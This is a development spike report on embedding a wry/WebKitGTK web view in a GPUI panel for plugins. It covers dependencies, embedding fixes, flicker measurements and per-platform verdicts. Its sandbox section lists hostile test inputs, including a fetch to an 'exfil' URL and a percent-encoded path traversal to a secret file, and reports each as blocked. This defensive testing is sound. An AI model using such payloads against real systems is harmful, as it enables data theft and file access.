# Spike: web view panels for full-trust plugins (`#1882`)

Phase 0 check of embedding `wry 0.58` inside a docked GPUI `0.3.0` panel for full-trust plugins (owner decisions Q1145–Q1147). Spike code lives on branch `spike/webview` (`e22d16c61`) in `spikes/webview/` and is not merged; this report records what was built, measured and verified.

Tested 2026-12-10. Sections 1 to 6 report facts and measurements from the spike. Section 7 states the platform verdicts and what Phase 1 should build.

## 1. Machine, pins and licences

- **Host:** Linux `7.3.6-16-omarchy` x86_64, AMD Ryzen 5 5600 (6 cores), 31 GiB RAM, `webkit2gtk-4.1` `2.54.4`, `gtk+-3.0` `3.24.52`, Rust `1.100.1`.
- **Display & GPU adapter:** run under `/home/altq/Work/hikari-wt/bin/vx11` (private Xvfb + private D-Bus + browser-launch recorder). `window.gpu_specs()` reported **`NVIDIA GeForce GTX 1070 Ti`**, **`is_software=false`**, driver `NVIDIA 580.196.11` (hardware GPU, not software).
- **Build footprint (`out/cargo/n8`, debug + tests + clippy):** `9.1 GiB` on disk, peak build memory `4.4 GiB` (`CARGO_BUILD_JOBS=2`), spike binary runtime peak `169–506 MiB` (WebKitGTK child processes included in cgroup).

### Direct crates and licences (all GPL-3.0 compatible)

| Crate | Version | Scope | Licence | Notes |
|---|---|---|---|---|
| `gpui` | `=0.3.0` | all | Apache-2.0 | Pinned per Q1139. |
| `gpui_platform` | `=0.3.0` | all | Apache-2.0 | **Must** enable `features = ["x11", "wayland"]`; default is headless-only on Linux. |
| `wry` | `0.58.2` | all | Apache-2.0 OR MIT | `default-features = false, features = ["os-webview", "x11", "linux-body"]`. Custom protocols are built in (no `protocol` feature). |
| `dpi` | `0.1.2` | all | Apache-2.0 | Matches `wry::Rect`. |
| `http` | `1.x` | all | MIT OR Apache-2.0 | Custom protocol request/response types. |
| `image` | `0.25.10` | all | MIT OR Apache-2.0 | `default-features = false, features = ["png"]`; wraps BGRA frames for `gpui::RenderImage` and decodes WebView2 PNG snapshots. |
| `raw-window-handle` | `0.6.2` | all | MIT OR Apache-2.0 OR Zlib | Bridges GPUI window handle to `wry`. |
| `serde` / `serde_json` | `1.x` | all | MIT OR Apache-2.0 | JSON-RPC 2.0 and init payload. |
| `smallvec` | `1.16.6` | all | MIT OR Apache-2.0 | Required by `gpui::RenderImage::new`. |
| `gtk` | `0.19.0` | Linux | MIT | Must match `wry 0.58.2`'s `gtk-sys 0.19.0` (`gtk 0.18` conflicts on `links = "gtk-3"`). Re-exports `cairo`, `gio`, `glib`. |
| `webkit2gtk` | `3.1.0` | Linux | MIT | Matches `wry 0.58.2`; provides `WebViewExt::snapshot`. |
| `x11rb` | `0.13.2` | Linux | MIT OR Apache-2.0 | Used by the spike's X11 pixel flicker probe (`get_image`). |
| `webview2-com` | `0.39.1` | Windows | MIT | Matches `wry 0.58.2`; provides `CapturePreviewCompletedHandler`. |
| `windows` | `0.62.x` | Windows | MIT OR Apache-2.0 | Matches `wry 0.58.2`; `IStream` / `SHCreateMemStream` for `CapturePreview`. |

## 2. Child embedding & integration surprises found

Four concrete platform details surfaced immediately during build and live testing:

1. **GPUI `XcbWindowHandle` vs `wry` `XlibWindowHandle`:** `gpui_platform_linux 0.3.0`'s `X11Window::window_handle()` returns `RawWindowHandle::Xcb`, while `wry 0.58.2`'s `InnerWebView::new_x11` matches only `RawWindowHandle::Xlib` and returns `Err(Error::UnsupportedWindowHandle)` otherwise. Wrapping the 32-bit X11 XID in a 6-line `XlibParentHandle` (`RawWindowHandle::Xlib(XlibWindowHandle::new(xcb.window.get() as c_ulong))`) bridges them cleanly with zero X11 errors.
2. **Disambiguating `HasWindowHandle::window_handle`:** `gpui::Window` has an inherent `window_handle(&self) -> AnyWindowHandle` that shadows `raw_window_handle::HasWindowHandle::window_handle`. Callers must qualify `HasWindowHandle::window_handle(window)`.
3. **`gpui_platform` Linux features:** `gpui_platform = "=0.3.0"` defaults to `["multithreaded"]` only. Without `features = ["x11", "wayland"]`, `gpui_platform::application()` falls back silently to `HeadlessConnection` with no `RawWindowHandle` and `gpu_specs() == None`.
4. **GTK main-loop pumping on GPUI's thread:** `wry`'s X11 backend creates a `gtk::Window` bound to the foreign X11 child window via `gdk_x11_window_foreign_new_for_display`. Calling `gtk::init()` once before `build_as_child` and draining `while gtk::events_pending() { gtk::main_iteration_do(false); }` on an 8 ms GPUI main-thread timer drove WebKitGTK IPC, navigation, custom protocols, rendering and snapshots cleanly without blocking GPUI.
5. **Custom protocol origin difference (Linux vs Windows):** `wry` serves `hikari-plugin://<plugin-id>/<path>` on Linux WebKitGTK and `https://hikari-plugin.<plugin-id>/<path>` on Windows WebView2 (with `with_https_scheme(true)`). Both `plugin_url()` and `allow_navigation()` handle both forms, and `serve_plugin_request()` checks `uri.host()` against both `<plugin-id>` and `hikari-plugin.<plugin-id>`.

## 3. Docked layout, resize and platform gating

- **Layout (`set_bounds` from `paint`):** `WebViewHost::sync_bounds` runs from a `gpui::canvas` `paint` closure using GPUI's logical `Bounds<Pixels>` converted to `wry::Rect` (`dpi::LogicalPosition` / `dpi::LogicalSize`), deduplicated so static frames perform zero X11 calls.
- **Resize sweep (20 dock-width steps, `320 px` to `482 px`, under `vx11`):** median `20–24 µs`, max `29–32 µs` per step, zero X11 errors or clipping drift.
- **Native Wayland gating:** `detect_support` inspects `HasWindowHandle::window_handle(window)` for `RawWindowHandle::Wayland`. Tested both in unit tests and live via `--simulate-wayland` under `vx11`: GTK/WebKitGTK is never initialized, GPUI renders `"This panel needs X11"` with a `"Restart on XWayland"` button, and `xwayland_relaunch_command` strips `WAYLAND_DISPLAY`/`WAYLAND_SOCKET` and sets `GDK_BACKEND=x11` and `XDG_SESSION_TYPE=x11`.
- **AlmaLinux 9 gating:** `parse_almalinux9` parses `/etc/os-release` (`ID=almalinux` + `VERSION_ID=9*`). Tested in unit tests and live via `--simulate-almalinux9` under `vx11`: web view creation is skipped and GPUI renders the disabled notice.

## 4. Sandboxing, hostile test page, bridge and shortcuts

All 8 unit tests (`cargo test`) and all 11 live end-to-end checks (`--self-test` under `vx11`) passed, with `cargo clippy --all-targets -- -D warnings` clean and `VX11_OPENED_BYTES=0` (zero external browser launches):

| Check | Mechanism | Result |
|---|---|---|
| Pre-load theme & locale | `with_initialization_script` injects frozen `window.hikari` + CSS vars before `<script src="/panel.js">` runs | **PASS** (`locale=en-US`, `theme=dark` present on first JS line) |
| Live theme push | `evaluate_script("window.__hikariTheme(...)")` updates CSS vars & fires `onTheme` | **PASS** (`dark=false`, `accent=#2563eb`) |
| JSON-RPC granted call | `with_ipc_handler` checks `GrantSet` before dispatch; replies via `window.__hikariReply` | **PASS** (`api.version=1`, `document.line_count=42`) |
| JSON-RPC ungranted call | `files.read_secret` not in `GrantSet` | **PASS** (`code=-32001`, `kind=permission_denied`) |
| Shortcut forwarding | `keydown` capture forwards `Ctrl+S`, `Ctrl+Shift+P`, `Escape` always, and `Ctrl+Z` only outside `<input>`/`<textarea>`/`contentEditable` | **PASS** (`["Ctrl+s", "Escape"]` forwarded; `Ctrl+z` inside `<input>` stayed local) |
| Hostile inline `<script>` | CSP `script-src 'self'` (no `'unsafe-inline'`) | **PASS** (`ran=false`) |
| Hostile `fetch("https://example.com/exfil")` | CSP `connect-src 'none'` | **PASS** (`TypeError: Load failed`) |
| Hostile remote `<img>` | CSP `img-src 'self' data: blob:` | **PASS** (`naturalWidth=0`) |
| Hostile `window.open` + `<a target="_blank">` | WebKitGTK default blocks scripted popups (`popup=null`) + `with_new_window_req_handler` returns `NewWindowResponse::Deny` | **PASS** (`popup=null`, `VX11_OPENED_BYTES=0`) |
| Hostile traversal `/%2e%2e/secret.txt` | Percent-decode + `Component::ParentDir` + `canonicalize().starts_with(root)` returns `403` | **PASS** (blocked in unit test `403` and live `fetch`) |
| Hostile external navigation `location.href = "https://example.com/escape"` | `with_navigation_handler` allows only plugin origin | **PASS** (`blocked_navigations=1`, `href` stayed on `hikari-plugin://demo-panel/hostile.html`) |

## 5. Overlay snapshot & menu open/close flicker measurement

On Linux WebKitGTK, `WebViewExt::snapshot(SnapshotRegion::Visible, SnapshotOptions::NONE, ...)` renders into a Cairo `ARgb32` surface (already BGRA on little-endian x86_64 — zero channel swap into `gpui::RenderImage`). Every captured snapshot matched the test page's center `#224466` (`rgb(34, 68, 102)`) exactly (`20/20` non-blank).

To measure flicker objectively rather than by eye, the spike sampled an `8×8` pixel patch at the center of the web view rect directly from the X11 window via `x11rb::get_image` right after every menu open and menu close across **20 consecutive cycles**, counting any frame whose pixels dropped to GPUI background (`#181920`), black (`#000000`) or white (`#ffffff`):

| Swap strategy (20 open/close cycles, X11/`Xvfb`, GTX 1070 Ti) | Non-blank snapshots | Median / max capture | GPUI `gap_frames` | Open flicker | Close flicker | Failure mode observed |
|---|---:|---:|---:|---:|---:|---|
| `naive-unmap` (`set_visible(false)` before GPUI paints + `set_visible(true)` on close, immediate GTK pump) | 20/20 | 26.2 ms / 31.7 ms | 0 | **1/20** | **3/20** | Exposed unpresented GPUI frame on open; `XMapWindow` painted black on close. |
| `present-before-unmap` (paint snapshot 2 frames before `set_visible(false)`, `set_visible(true)` on close without immediate GTK pump) | 20/20 | 21.8 ms / 37.3 ms | 0 | **0/20** | **20/20** | `wry`'s `XCreateSimpleWindow(..., background_pixel=0)` clears to `(0, 0, 0)` black on `XMapWindow` until GTK services `Expose`. |
| **`present-before-park`** (paint snapshot 2 frames before moving X11 child to `(-20000, -20000)`, move back to panel bounds on close, clear snapshot 2 frames later) | **20/20** | **30.3 ms / 31.7 ms** | **0** | **0/20** | **0/20** | **None.** Child stays mapped so X11 never paints `background_pixel=0` on restore. |

**Key finding:** Using `wry::WebView::set_visible(false/true)` on X11 causes deterministic black close-flicker because `wry` creates its X11 container with `background_pixel = 0` (`wry-0.58.2/src/webkitgtk/mod.rs:219`) and maps/unmaps it. Parking the child window offscreen (`set_bounds` at `(-20000, -20000)`) after presenting the GPUI snapshot eliminates **both** open and close flicker (`0/20` open, `0/20` close) at ~30 ms capture latency on open.

## 6. Windows (WebView2) status

The Windows code path in `spikes/webview/` (`build_as_child(window)` directly on GPUI's `Win32WindowHandle`, `with_https_scheme(true)` for `hikari-plugin`, and `ICoreWebView2::CapturePreview` -> PNG -> BGRA `RenderImage` via `SHCreateMemStream`) is written and ready on branch `spike/webview` (`e22d16c61`), but has **not yet been compiled or executed on Windows** because WebView2 runtime testing waits for the coordinator's Winix VM window (per `brief.md`).

Things to verify in that VM window before locking Phase 1 Windows swap timing:
- `build_as_child` + `set_bounds` under 100% and 150% DPI scaling (`WM_DPICHANGED`).
- `CapturePreview` latency and whether `set_visible(false/true)` vs offscreen parking flickers on WebView2.
- All 11 `--self-test` checks (normal + hostile page) under WebView2 with `with_https_scheme(true)`.

## 7. Verdicts and Phase 1 recommendations

| Platform | Verdict | Notes |
|---|---|---|
| **Linux X11 / XWayland (WebKitGTK 4.1)** | **GO** | Verified live on hardware GPU (`GTX 1070 Ti`) under `vx11`: embedding, resize, CSP/sandbox, hostile page, JSON-RPC grants, theme/locale pre-load, shortcut forwarding and `0/20` open + `0/20` close flicker all pass. |
| **Linux native Wayland** | **GO (with fallback)** | `"This panel needs X11"` + `"Restart on XWayland"` relaunch works cleanly without touching GTK/WebKitGTK. |
| **AlmaLinux 9** | **OFF (as planned)** | Disabled via `/etc/os-release` check; Phase 1 should also gate `wry`/`webkit2gtk` behind a Cargo feature (`webview-panel`, default on for Arch/Ubuntu/Windows, off for AlmaLinux 9 builds) so AlmaLinux 9 packages have zero `libwebkit2gtk-4.1` link dependency. |
| **Windows (WebView2)** | **Pending VM verification** | Portable design and `CapturePreview` implementation are in place on `spike/webview`; confirm live in the coordinator's Winix VM window before closing Windows risk. |

### What Phase 1 should build

1. **Crate boundary:** a dedicated `src/crates/webview-panel/` crate (behind a Cargo feature `webview-panel` on Linux so AlmaLinux 9 drops `webkit2gtk` at link time) with `#![forbid(unsafe_code)]` everywhere except a tiny platform-handle shim module (`XlibParentHandle` on Linux X11; COM `IStream`/`CapturePreview` on Windows) with one-line `// SAFETY:` comments.
2. **Overlay swap protocol:** use **present-before-park** on Linux X11 (capture snapshot -> paint `RenderImage` for 2 frames -> park child at `(-20000, -20000)` and open GPUI overlay; on close, restore bounds -> keep snapshot painted 2 frames -> drop snapshot). Verify in the Winix VM whether WebView2 should also park offscreen or use `set_visible`.
3. **Security defaults:** keep `PLUGIN_CSP` with `script-src 'self'` (no `'unsafe-inline'`), `connect-src 'none'`, `img-src 'self' data: blob:`, canonical root containment on `hikari-plugin`, same-origin navigation allowlist, `NewWindowResponse::Deny`, and per-plugin grant checks on every JSON-RPC method before dispatch.
4. **Menu / overlay integration:** connect the GPUI menu/modal/popover open & close hooks to a shared `WebViewOverlayCoordinator` so any GPUI overlay overlapping a docked web view panel triggers the snapshot swap automatically.
5. **Licensing & `cargo-deny`:** all direct crates (`wry`, `gtk`, `webkit2gtk`, `webview2-com`, `windows`, `dpi`, `http`, `image`, `raw-window-handle`, `smallvec`) are MIT or Apache-2.0 (GPL-3.0 compatible). Note that pulling `gtk 0.19` + `gpui 0.3.0` introduces transitive version duplicates already in GPUI's dependency graph (`hashbrown`, `thiserror`, `zbus`, `ashpd`, `getrandom`), which fit under Q1143's reviewed exception list.
